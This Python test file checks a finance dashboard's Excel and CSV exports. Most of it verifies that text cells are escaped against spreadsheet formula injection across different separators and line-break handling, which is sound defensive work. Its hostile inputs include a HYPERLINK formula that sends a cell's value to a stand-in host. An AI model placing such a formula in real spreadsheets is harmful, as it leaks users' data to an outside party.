from pathlib import Path
import shutil
import sys

import pandas as pd
import pytest
from openpyxl import load_workbook

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "scripts"))

from exports import export_plot_images, export_results_to_csv_folder, export_results_to_excel  # noqa: E402
from plots import plot_risk_return_scatter  # noqa: E402


def sample_outputs():
    metrics = pd.DataFrame(
        {
            "Ticker": ["AAPL"],
            "Total Return": [0.05],
            "Annualized Return": [0.10],
            "Annualized Volatility": [0.20],
            "Sharpe Ratio": [0.5],
            "Max Drawdown": [-0.03],
            "Observations": [10],
            "Data Completeness": ["Complete"],
            "Currency": ["USD"],
        }
    )
    corr = pd.DataFrame({"AAPL": [1.0]}, index=["AAPL"])
    regressions = pd.DataFrame({"Y Ticker": ["AAPL"], "X Ticker": ["SPY"], "beta": [1.1]})
    return metrics, corr, regressions, ["sample warning"]


def test_excel_export_creates_workbook():
    metrics, corr, regressions, warnings = sample_outputs()
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-excel"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    output = export_results_to_excel(str(temp_dir / "results.xlsx"), metrics, corr, regressions, warnings)
    assert Path(output).exists()
    workbook = load_workbook(output)
    assert {"Dashboard Metrics", "Correlation Matrix", "Regression Results", "Warnings", "Charts"}.issubset(workbook.sheetnames)


def test_excel_export_inserts_chart_sheet_images():
    metrics, corr, regressions, warnings = sample_outputs()
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-excel-chart"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    chart_path = plot_risk_return_scatter(metrics, str(temp_dir / "risk_return.png"))
    output = export_results_to_excel(
        str(temp_dir / "results.xlsx"),
        metrics,
        corr,
        regressions,
        warnings,
        {"Risk / Return Scatter": chart_path},
    )
    workbook = load_workbook(output)
    assert "Charts" in workbook.sheetnames
    assert len(workbook["Charts"]._images) == 1


def test_excel_export_skips_missing_plot_paths():
    metrics, corr, regressions, warnings = sample_outputs()
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-excel-missing-chart"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    output = export_results_to_excel(
        str(temp_dir / "results.xlsx"),
        metrics,
        corr,
        regressions,
        warnings,
        {"Missing Chart": str(temp_dir / "missing.png")},
    )
    workbook = load_workbook(output)
    warning_values = [cell.value for cell in workbook["Warnings"]["A"] if cell.value]
    assert any("Chart skipped" in value for value in warning_values)


def test_csv_export_creates_expected_files():
    metrics, corr, regressions, warnings = sample_outputs()
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-csv"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    folder = Path(export_results_to_csv_folder(str(temp_dir), metrics, corr, regressions, warnings))
    assert (folder / "dashboard_metrics.csv").exists()
    assert (folder / "correlation_matrix.csv").exists()
    assert (folder / "regression_results.csv").exists()
    assert (folder / "warnings.csv").exists()


def test_plot_image_export_creates_jpg_folder():
    metrics, _corr, _regressions, _warnings = sample_outputs()
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-images"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    chart_path = plot_risk_return_scatter(metrics, str(temp_dir / "risk_return.png"))
    folder = export_plot_images(temp_dir, {"Risk / Return Scatter": chart_path}, "20260609_120000")
    assert (folder / "risk_return_scatter.jpg").exists()


def test_plot_image_export_skips_missing_paths_without_crashing():
    temp_dir = Path(__file__).resolve().parents[2] / "files" / "run-temp" / "exports-images-missing"
    if temp_dir.exists():
        shutil.rmtree(temp_dir)
    temp_dir.mkdir(parents=True)
    folder = export_plot_images(temp_dir, {"Missing Chart": str(temp_dir / "missing.png")}, "20260609_120000")
    assert folder.exists()
    assert (folder / "image_export_warnings.txt").exists()


# ------------------------------------------------ formula injection (SD-03)
HOSTILE = ["=1+1", '=HYPERLINK("http://example.invalid/?x="&A2,"USD")', "+1+1", "-2+3", "@SUM(1+1)", "\t=1+1", "\r=1+1", "\n=1+1", "＝1+1"]


def hostile_tables():
    metrics = pd.DataFrame({"Ticker": HOSTILE, "Total Return": [-0.05 * i for i in range(len(HOSTILE))], "Observations": range(len(HOSTILE)), "Data Completeness": "Complete", "Currency": HOSTILE[::-1]})
    corr = pd.DataFrame([[1.0, -0.25], [-0.25, 1.0]], index=["=2+2", "AAPL"], columns=["=2+2", "AAPL"])
    regressions = pd.DataFrame({"Y Ticker": ["=3+3"], "X Ticker": ["@X"], "beta": [-1.5], "observations": [30], "note": ["=4+4"]})
    index = pd.to_datetime(["2024-01-02", "2024-01-03"])
    prices = pd.DataFrame({"=2+2": [100.123456789012, 99.5], "AAPL": [float("nan"), 1e-7]}, index=index)
    returns = pd.DataFrame({"=2+2": [-0.0062263, 0.5], "AAPL": [0.1, -0.1]}, index=index)
    return metrics, corr, regressions, prices, returns


def test_text_columns_really_have_the_new_pandas_dtype():
    """The guard looked for dtype object, which pandas 3 no longer gives to text columns."""
    assert hostile_tables()[0]["Currency"].dtype != object


def test_no_text_becomes_a_formula_in_the_workbook_and_numbers_are_unchanged(tmp_path):
    metrics, corr, regressions, prices, returns = hostile_tables()
    settings = {"tickers": [{"ticker": "=5+5"}], "benchmark": "=6+6", "risk_free_rate": 0.04}
    path = export_results_to_excel(str(tmp_path / "x.xlsx"), metrics, corr, regressions, ["=7+7"], prices=prices, returns=returns, settings=settings)
    book = load_workbook(path)
    cells = [c for sheet in book for row in sheet.iter_rows() for c in row if c.value is not None]
    assert [c.coordinate for c in cells if c.data_type == "f"] == [], "no formula cell anywhere"
    assert [c.value for c in cells if isinstance(c.value, str) and c.value[:1] in "=+-@\t\r\n＝"] == []
    sheet = book["Dashboard Metrics"]
    assert all(str(sheet.cell(r, 5).value).startswith("'") for r in range(2, 2 + len(HOSTILE)))
    assert [sheet.cell(r, 2).value for r in range(2, 2 + len(HOSTILE))] == pytest.approx(metrics["Total Return"].tolist(), rel=1e-14)
    assert all(sheet.cell(r, 2).data_type == "n" for r in range(2, 2 + len(HOSTILE))), "negative numbers stay numbers"
    assert book["Correlation Matrix"]["A2"].value == "'=2+2" and book["Correlation Matrix"]["B1"].value == "'=2+2" and book["Correlation Matrix"]["C2"].value == -0.25
    assert book["Regression Results"]["C2"].value == -1.5 and book["Regression Results"]["E2"].value == "'=4+4"
    assert book["Prices"]["B2"].value == 100.123456789012 and book["Prices"]["A2"].value.date().isoformat() == "2024-01-02" and book["Prices"]["C2"].value is None


def test_no_text_becomes_a_formula_in_the_csv_files_and_they_read_back(tmp_path):
    import csv
    metrics, corr, regressions, prices, returns = hostile_tables()
    folder = Path(export_results_to_csv_folder(str(tmp_path / "csv"), metrics, corr, regressions, ["=7+7"], prices=prices, returns=returns, settings={"benchmark": "=6+6"}))
    seen = 0
    for file in folder.glob("*.csv"):
        with file.open(newline="", encoding="utf-8") as handle:
            for row in csv.reader(handle):
                for cell in row:
                    seen += 1
                    if cell[:1] in ("=", "+", "-", "@", "\t", "\r", "\n", "＝"):
                        float(cell)  # only a real number may begin with a sign
    assert seen > 60
    with (folder / "dashboard_metrics.csv").open(newline="", encoding="utf-8") as handle:
        rows = list(csv.DictReader(handle))
    # After a tab or a line break the text could still start a cell of its own, so it is marked there too.
    assert [r["Ticker"] for r in rows] == ["'" + h if h[0] not in "\t\r\n" else f"'{h[0]}'{h[1:]}" for h in HOSTILE] and [float(r["Total Return"]) for r in rows] == metrics["Total Return"].tolist()
    with (folder / "prices.csv").open(newline="", encoding="utf-8") as handle:
        rows = list(csv.reader(handle))
    assert rows[0] == ["Date", "'=2+2", "AAPL"] and rows[1] == ["2024-01-02", "100.123456789012", ""] and float(rows[2][2]) == 1e-7


def test_ordinary_tables_are_exported_unchanged():
    from exports import _safe_frame
    metrics, corr, regressions, _warnings = sample_outputs()
    for frame in (metrics, corr, regressions):
        pd.testing.assert_frame_equal(_safe_frame(frame), frame)
    assert _safe_frame(None).empty


# ------------------------------------------------ CSV read with another separator (R1-02)
# The file is written with commas, but the reader decides: ";" is the list separator in much of
# Europe, and a tab when the file is pasted or imported as text. Then ";" or a tab inside a value
# starts a new cell. Excel's text import also ends the row at a line break inside quotes, and
# then a comma inside a value starts a new cell too.
SEPARATORS = [",", ";", "\t", ",;\t"]
READINGS = [(s, quoted_breaks) for s in SEPARATORS for quoted_breaks in (True, False)]
INNER = {  # text: what the CSV file holds instead
    "x;=1+1": "x;'=1+1",
    "x;+1+1;y": "x;'+1+1;y",
    "x;-1+1;y": "x;'-1+1;y",
    "x;@SUM(1,1);y": "x;'@SUM(1,1);y",
    "x;\uff1d1+1": "x;'\uff1d1+1",
    "x\t=1+1": "x\t'=1+1",
    "x\n=1+1\ny": "x\n'=1+1\ny",
    "x\r=1+1\ry": "x\r'=1+1\ry",
    "x\r\n=1+1\r\ny": "x\r\n'=1+1\r\ny",
    'x;"=1+1;y': "x;'\"=1+1;y",
    'x\n"=1+1\ny': "x\n'\"=1+1\ny",
    "a, b;=1+1;c": "a, b;'=1+1;c",
    "a;\t=1+1;;=2+2;c": "a;\t'=1+1;;'=2+2;c",
    "=1+1;=2+2": "'=1+1;'=2+2",
    "x\ny,=1+1,z": "x\ny,'=1+1,z",
    'x\r\n",=1+1,y': "x\r\n\",'=1+1,y",
    'x\n",""-1+1,y': "x\n\",'\"\"-1+1,y",
}
ORDINARY = ["Close; 5 gaps", "Down; -5% in March", "a, b; c", "2024-01-02;2024-01-03", "beta = 1.2", "BRK-B", "RY.TO", "S&P 500; TSX",
            "https://example.invalid/?a=1&b=2", 'He said "x"; y', "line one\nline two", "AAPL: Yahoo Finance; close | MSFT: Yahoo Finance; close", "10 prices, -5% in all", "\u00c9nergie \u2013 S\u00e3o"]


def cells(text, separators, quoted_breaks=True):
    """The rows a spreadsheet makes of a CSV text. A quote counts only at the start of a cell, and
    what follows the closing quote is added as it is (desktop Excel reads it that way too).
    quoted_breaks: a line break between quotes belongs to the cell; if not, it ends the row."""
    rows, row, cell, i, start = [], [], "", 0, True
    while i < len(text):
        c = text[i]
        if start and c == '"':
            i += 1
            while i < len(text) and not (text[i] == '"' and text[i + 1:i + 2] != '"') and (quoted_breaks or text[i] not in "\r\n"):
                cell += text[i]
                i += 2 if text[i] == '"' else 1
            start = False
            i -= text[i:i + 1] in ("\r", "\n")  # the row ends below
        elif c in separators:
            row, cell, start = [*row, cell], "", True
        elif c in "\r\n":
            rows, row, cell, start = [*rows, [*row, cell]], [], "", True
            i += c == "\r" and text[i + 1:i + 2] == "\n"
        else:
            cell, start = cell + c, False
        i += 1
    return [*rows, [*row, cell]] if row or cell else rows


def formula_cells(folder, separators, quoted_breaks):
    found = []
    for file in sorted(folder.glob("*.csv")):
        for row in cells(file.read_bytes().decode("utf-8"), separators, quoted_breaks):
            for cell in row:
                if cell[:1] in tuple("=+-@\uff1d\uff0b\uff0d\uff20"):
                    try:
                        float(cell)  # only a real number may begin with a sign
                    except ValueError:
                        found.append((file.name, cell))
    return found


def export_everywhere(folder, texts):
    """Each text as data, row label, header, note, warning and setting of the CSV export."""
    count = len(texts)
    metrics = pd.DataFrame({"Ticker": texts, "Total Return": [-0.05 * i for i in range(count)], "Currency": texts[::-1], "Data Completeness": texts})
    corr = pd.DataFrame([[-0.25] * count] * count, index=pd.Index(texts, name=texts[0]), columns=texts)
    regressions = pd.DataFrame({"Y Ticker": texts, "X Ticker": texts, "beta": [-1.5] * count, "note": texts})
    prices = pd.DataFrame([[1.5] * count, [2.5] * count], index=pd.to_datetime(["2024-01-02", "2024-01-03"]), columns=texts)
    settings = {"tickers": [{"ticker": t} for t in texts], "benchmark": texts[0], "series_sources": " | ".join(f"{t}: {t}" for t in texts), **{f"other {i}": t for i, t in enumerate(texts)}}
    return Path(export_results_to_csv_folder(str(folder), metrics, corr, regressions, texts, prices=prices, returns=-prices, settings=settings))


def test_the_csv_reader_of_these_tests_agrees_with_pythons(tmp_path):
    import csv
    import io
    folder = export_everywhere(tmp_path, [*INNER, *ORDINARY])
    for file in folder.glob("*.csv"):
        text = file.read_bytes().decode("utf-8")
        for separator in ",;\t":
            assert cells(text, separator) == list(csv.reader(io.StringIO(text, newline=""), delimiter=separator)), (file.name, separator)


@pytest.mark.parametrize("separators,quoted_breaks", READINGS)
def test_no_csv_cell_starts_a_formula_whichever_separator_is_used(tmp_path, separators, quoted_breaks):
    folder = export_everywhere(tmp_path, [*INNER, *HOSTILE])
    assert len(list(folder.glob("*.csv"))) == 7
    assert formula_cells(folder, separators, quoted_breaks) == []


@pytest.mark.parametrize("separators,quoted_breaks", READINGS)
def test_random_texts_start_no_formula_either(tmp_path, separators, quoted_breaks):
    import random
    rng = random.Random(1)
    texts = ["".join(rng.choice("=+-@;;\t\r\n\"\"',, x1\uff1d") for _ in range(rng.randint(1, 12))) for _ in range(3000)]
    export_results_to_csv_folder(str(tmp_path), pd.DataFrame({"Ticker": texts, "Currency": texts[::-1]}), None, None, texts)
    assert formula_cells(tmp_path, separators, quoted_breaks) == []


def test_a_mark_is_added_only_where_a_formula_could_start(tmp_path):
    folder = export_everywhere(tmp_path, [*INNER, *ORDINARY])
    expected = [*INNER.values(), *ORDINARY]
    table = {name: cells((folder / f"{name}.csv").read_bytes().decode("utf-8"), ",") for name in ("dashboard_metrics", "correlation_matrix", "regression_results", "warnings", "prices", "returns", "settings")}
    assert [r[0] for r in table["dashboard_metrics"][1:]] == expected and [r[2] for r in table["dashboard_metrics"][1:]] == expected[::-1]
    assert table["correlation_matrix"][0] == [expected[0], *expected] and [r[0] for r in table["correlation_matrix"][1:]] == expected
    assert [r[3] for r in table["regression_results"][1:]] == expected
    assert table["warnings"] == [["Warning"], *([t] for t in expected)]
    assert table["prices"][0] == table["returns"][0] == ["Date", *expected]
    settings = dict(table["settings"])
    assert [settings[f"other {i}"] for i in range(len(expected))] == expected and settings["benchmark"] == expected[0]
    # Numbers, signs and dates are what they were.
    assert [float(r[1]) for r in table["dashboard_metrics"][1:]] == [-0.05 * i for i in range(len(expected))]
    assert table["returns"][1] == ["2024-01-02", *["-1.5"] * len(expected)] and {c for r in table["correlation_matrix"][1:] for c in r[1:]} == {"-0.25"}


def test_the_workbook_keeps_separators_inside_text_as_they_are(tmp_path):
    # A workbook has no separators: its cells are marked at the first character only, as before.
    texts = ["x;=1+1", "x\n=1+1", "Close; 5 gaps"]
    metrics = pd.DataFrame({"Ticker": texts})
    path = export_results_to_excel(str(tmp_path / "x.xlsx"), metrics, pd.DataFrame(), pd.DataFrame(), texts)
    book = load_workbook(path)
    assert [c.value for c in book["Dashboard Metrics"]["A"][1:]] == texts == [c.value for c in book["Warnings"]["A"][1:]]
